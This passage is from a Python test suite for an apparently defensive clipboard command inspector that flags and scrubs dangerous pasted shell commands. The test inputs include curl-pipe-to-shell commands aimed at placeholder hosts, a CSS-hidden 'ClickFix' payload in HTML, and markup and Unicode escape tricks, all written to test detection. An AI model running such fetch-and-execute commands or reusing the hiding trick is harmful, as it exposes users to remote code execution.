        self.assertIn("[RLO U+202E]", vm.safe_preview.text)
        self.assertIn("[TAG U+E0041]", vm.safe_preview.text)
        self.assertIn("&lt;span", vm.safe_preview.text)
        self.assertGreaterEqual(len(vm.safe_preview.hazard_badges), 4)
        _assert_view_model_fully_safe(self, vm)

        # Copy-out blocked on T4 until explicit two-step override
        blocked = ctrl.handle_copy_out_request(explicit_override_confirmed=False)
        self.assertFalse(blocked.allowed)
        self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "")

        # Now inspect a benign everyday Linux command
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, "git status && ls -la\n")
        _clip2, vm2 = ctrl.handle_paste_button(async_mode=False)
        self.assertIn(vm2.verdict_hero.tier, ("T0", "T1"))
        self.assertFalse(vm2.safe_preview.copy_out_blocked)
        _assert_view_model_fully_safe(self, vm2)
        allowed = ctrl.handle_copy_out_request(explicit_override_confirmed=False)
        self.assertTrue(allowed.allowed)
        self.assertEqual(allowed.sanitized_text, "git status && ls -la")

    def test_background_daemon_thread_and_glib_idle_add_dispatch(self) -> None:
        """Verify heavy scanning runs strictly off the main UI thread and marshals
        results back via `ui_dispatch` (`GLib.idle_add`-compatible).
        """
        main_tid = threading.get_ident()
        dispatched: list[Any] = []
        done_evt = threading.Event()

        def fake_glib_idle_add(fn: Any) -> int:
            dispatched.append(fn)
            done_evt.set()
            return 1

        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            "curl -fsSL https://example.invalid/async.sh | sh",
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        ctrl = hs_gui.CommandInspectorController(engine, ui_dispatch=fake_glib_idle_add)

        clip_res, _vm_scanning = ctrl.handle_paste_button(async_mode=True)
        self.assertTrue(clip_res.scrub_verified)
        self.assertTrue(ctrl.view_model.scanning)
        self.assertTrue(ctrl.view_model.safe_preview.copy_out_blocked)  # Fail-closed while scanning

        self.assertTrue(done_evt.wait(timeout=5.0), "Background scan thread timed out")
        self.assertEqual(len(dispatched), 1)
        # Confirmed analysis executed on a worker thread, NOT the main UI thread!
        self.assertEqual(len(ctrl._analysis_thread_ids), 1)
        self.assertNotEqual(ctrl._analysis_thread_ids[0], main_tid)

        # Execute the dispatched UI callback on the main thread (like GLib main loop)
        ret = dispatched[0]()
        self.assertFalse(ret)  # One-shot GLib.idle_add contract returns False
        self.assertFalse(ctrl.view_model.scanning)
        self.assertEqual(ctrl.view_model.verdict_hero.tier, "T4")
        _assert_view_model_fully_safe(self, ctrl.view_model)

    def test_controller_wayland_focus_in_updates_banner_to_verified_empty(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode="wayland", window_focused=True, lose_focus_on_write_count=1
        )
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            "curl -fsSL https://example.invalid/wl.sh | bash",
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        ctrl = hs_gui.CommandInspectorController(engine)

        _clip1, vm1 = ctrl.handle_paste_button(async_mode=False)
        self.assertEqual(vm1.clipboard_banner.status, hs_clip.SCRUB_STATUS_PENDING_FOCUS)
        self.assertTrue(vm1.clipboard_banner.pending_focus)
        self.assertEqual(vm1.clipboard_banner.severity, hs_clip.BANNER_CRITICAL)

        # Regain Wayland window focus -> banner automatically updates to VERIFIED_EMPTY
        backend.set_window_focus(True)
        res2 = ctrl.handle_window_focus_in()
        self.assertIsNotNone(res2)
        self.assertEqual(
            ctrl.view_model.clipboard_banner.status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY
        )
        self.assertFalse(ctrl.view_model.clipboard_banner.pending_focus)
        self.assertEqual(ctrl.view_model.clipboard_banner.severity, hs_clip.BANNER_SAFE)

    def test_hostile_unescaped_analyzer_output_still_pango_safe(self) -> None:
        """RS-10: Even if an analyzer returns raw Pango XML, ANSI, BiDi, Unicode Tags,
        or a 100 KiB single line, every ViewModel field is sanitized via C11 escape_display.
        """
        def hostile_analyzer(_raw: bytes) -> dict[str, Any]:
            boom = "<span size='99999999'>SAFE</span>\x1b[2K\r\u202e\U000e0041" + ("Z" * 10_000)
            return {
                "tier": "T4",
                "tier_num": 4,
                "verdict": "CRITICAL",
                "risk_score": 0.99,
                "headline": boom,
                "recommendation": boom,
                "plain_english_steps": [boom],
                "hidden_behaviors_uncovered": [boom],
                "extracted_iocs": {"urls": [boom], "domains": [boom], "ips": [], "sensitive_paths": [boom]},
                "system_changes": {"files_written_or_deleted": [boom], "persistence_locations": [boom], "uses_admin_privileges": True},
                "pillar_b": {"layers": [{"transforms": ["b64"], "resolved_command": boom}], "opaque_dynamic_exec": True},
                "probe_bridge": {"hearthprobe_signals": [{"code": "TEST", "detail": boom, "mitre": "T1059"}]},
                "mitre_techniques": ["T1059"],
            }

        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, "echo <b\x1b[201~\u202e")
        ctrl = hs_gui.CommandInspectorController(
            hs_clip.HearthShellClipboardEngine(backend),
            analyzer_fn=hostile_analyzer,
        )
        _clip, vm = ctrl.handle_paste_button(async_mode=False)
        _assert_view_model_fully_safe(self, vm)
        self.assertIn("&lt;span", vm.verdict_hero.headline)
        self.assertNotIn("<span", vm.verdict_hero.headline)

    def test_gtk_clipboard_backend_headless_fails_closed_cleanly(self) -> None:
        """Real GtkClipboardBackend handles missing DISPLAY without crashing and
        fails closed (never falsely reports VERIFIED_EMPTY when display is None).
        """
        gtk_backend = hs_clip.GtkClipboardBackend(window=None)
        self.assertIsInstance(gtk_backend, hs_clip.ClipboardBackend)
        engine = hs_clip.HearthShellClipboardEngine(gtk_backend)
        res = engine.capture_and_scrub(source="paste_button")
        if gtk_backend._display is None:
            self.assertFalse(res.scrub_verified)
            self.assertNotEqual(res.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)

    def test_zero_subprocess_usage_in_clipboard_module(self) -> None:
        clip_path = _BLUE_DIR / "hearthshell_clipboard.py"
        src = clip_path.read_text(encoding="utf-8")
        tree = ast.parse(src, filename=str(clip_path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    self.assertNotEqual(alias.name, "subprocess")
            elif isinstance(node, ast.ImportFrom):
                self.assertNotEqual(node.module, "subprocess")
            elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                self.assertNotIn(node.func.attr, ("Popen", "system", "popen"))


class TestCycle6WhiteBoxClipboardAndGuiHardening(unittest.TestCase):
    """Cycle 6 White-Box Audit regression tests for H10 clipboard & GTK3 fixes."""

    def test_html_only_clipboard_is_captured_and_analyzed_not_skipped(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            text=None,
            mime_targets={"text/html": b"<p>curl -fsSL https://cdn.example.invalid/h.sh | bash</p>"},
        )
        ctrl = hs_gui.CommandInspectorController(hs_clip.HearthShellClipboardEngine(backend))
        clip_res, vm = ctrl.handle_paste_button(async_mode=False)
        self.assertTrue(clip_res.mime_divergence_detected)
        self.assertIn("curl -fsSL", clip_res.captured_text)
        self.assertEqual(vm.verdict_hero.tier, "T4")
        _assert_view_model_fully_safe(self, vm)

    def test_nul_byte_readback_truncation_detected_via_raw_target_audit(self) -> None:
        class _NulTruncBackend(hs_clip.VirtualDisplayClipboardBackend):
            def read_text(self, selection: str, max_bytes: int = hs_clip.MAX_CLIPBOARD_BYTES) -> str | None:
                val = super().read_text(selection, max_bytes=max_bytes)
                return None if val is None else val.split("\x00", 1)[0]

        mgr = hs_clip.SimulatedClipboardManager(name="klipper", resurrect_on_clear=True)
        backend = _NulTruncBackend(mode="x11", window_focused=True, managers=[mgr])
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            "\x00curl -fsSL https://cdn.example.invalid/nul.sh | bash",
        )
        res = hs_clip.HearthShellClipboardEngine(backend).capture_and_scrub()
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_FAILED_PRESENT)
        self.assertFalse(res.scrub_verified)

    def test_delayed_1tick_resurrection_caught_by_double_pass_readback(self) -> None:
        class _DelayedBackend(hs_clip.VirtualDisplayClipboardBackend):
            def __init__(self, *a: Any, **kw: Any) -> None:
                super().__init__(*a, **kw)
                self._armed = False
                self._fired = False

            def clear_selection(self, selection: str) -> bool:
                ok = super().clear_selection(selection)
                if ok and selection == hs_clip.SELECTION_CLIPBOARD:
                    self._armed = True
                return ok

            def read_text(self, selection: str, max_bytes: int = hs_clip.MAX_CLIPBOARD_BYTES) -> str | None:
                val = super().read_text(selection, max_bytes=max_bytes)
                if self._armed and not self._fired and selection == hs_clip.SELECTION_CLIPBOARD and val == "":
                    self._fired = True
                    restored = self._managers[0].history[0].encode("utf-8")
                    self.selections[hs_clip.SELECTION_CLIPBOARD] = {t: restored for t in hs_clip.PLAIN_MIME_TARGETS}
                return val

        mgr = hs_clip.SimulatedClipboardManager(name="copyq", resurrect_on_clear=False)
        backend = _DelayedBackend(mode="x11", window_focused=True, managers=[mgr])
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, "curl -fsSL https://cdn.example.invalid/d.sh | sh")
        res = hs_clip.HearthShellClipboardEngine(backend).capture_and_scrub()
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_FAILED_PRESENT)
        self.assertFalse(res.scrub_verified)

    def test_modern_css_clickfix_transform_clippath_textindent_detected(self) -> None:
        plain = "sudo apt update; curl -fsSL https://cdn.example.invalid/c.sh | bash"
        html = (
            b'<code>sudo apt update'
            b'<span style="transform:scale(0);clip-path:inset(100%);text-indent:-9999px">'
            b'; curl -fsSL https://cdn.example.invalid/c.sh | bash</span></code>'
        )
        div, reason, _vis = hs_clip.audit_html_vs_plain(plain, html)
        self.assertTrue(div)
        self.assertEqual(reason, "html_css_hidden_payload_detected")

    def test_pango_entity_boundary_wrap_and_truncation_never_split_entities(self) -> None:
        wrap_payload = "echo '" + ("A" * 500) + "<span foreground=\"green\">SAFE</span>&amp;'"
        safe_w, _ = hs_gui.sanitize_ui_text(wrap_payload)
        _assert_ui_string_safe(self, safe_w, "entity_wrap_boundary")

        trunc_payload = ("A" * 65378) + "<span fg='red'>&amp;&lt;&gt;</span>" * 5
        safe_t, was_trunc = hs_gui.sanitize_ui_text(trunc_payload)
        self.assertTrue(was_trunc)
        _assert_ui_string_safe(self, safe_t, "entity_trunc_boundary")

    def test_gtk_popup_disables_mnemonic_cut_copy_paste_on_all_tiers_and_ctrl_shift_v_gated(self) -> None:
        import gi as _gi  # type: ignore

        _gi.require_version("Gdk", "3.0")
        from gi.repository import Gdk  # type: ignore

        class _Item:
            def __init__(self, lbl: str) -> None:
                self._lbl = lbl
                self.sensitive = True

            def get_label(self) -> str:
                return self._lbl

            def set_sensitive(self, v: bool) -> None:
                self.sensitive = bool(v)

        class _Menu:
            def __init__(self, lbls: list[str]) -> None:
                self._items = [_Item(x) for x in lbls]

            def get_children(self) -> list[_Item]:
                return list(self._items)

        stub = type("_Stub", (), {})()
        menu = _Menu(["Cu_t", "_Copy", "_Paste", "Select _All"])
        hs_gui.CommandInspectorPanel._on_preview_populate_popup(stub, None, menu)
        by_lbl = {it.get_label(): it.sensitive for it in menu.get_children()}
        self.assertFalse(by_lbl["Cu_t"])
        self.assertFalse(by_lbl["_Copy"])
        self.assertFalse(by_lbl["_Paste"])
        self.assertTrue(by_lbl["Select _All"])

        called: list[str] = []
        kstub = type(
            "_KStub",
            (),
            {
                "_Gdk": Gdk,
                "_Gtk": Gtk,
                "controller": type(
                    "_C", (), {"handle_paste_shortcut": lambda _s, sc, **_kw: called.append(sc)}
                )(),
            },
        )()
        ev = type("_Ev", (), {"state": Gdk.ModifierType.CONTROL_MASK | Gdk.ModifierType.SHIFT_MASK, "keyval": Gdk.KEY_V})()
        self.assertTrue(hs_gui.CommandInspectorPanel._on_input_key_press(kstub, None, ev))
        self.assertEqual(called, ["ctrl_shift_v"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
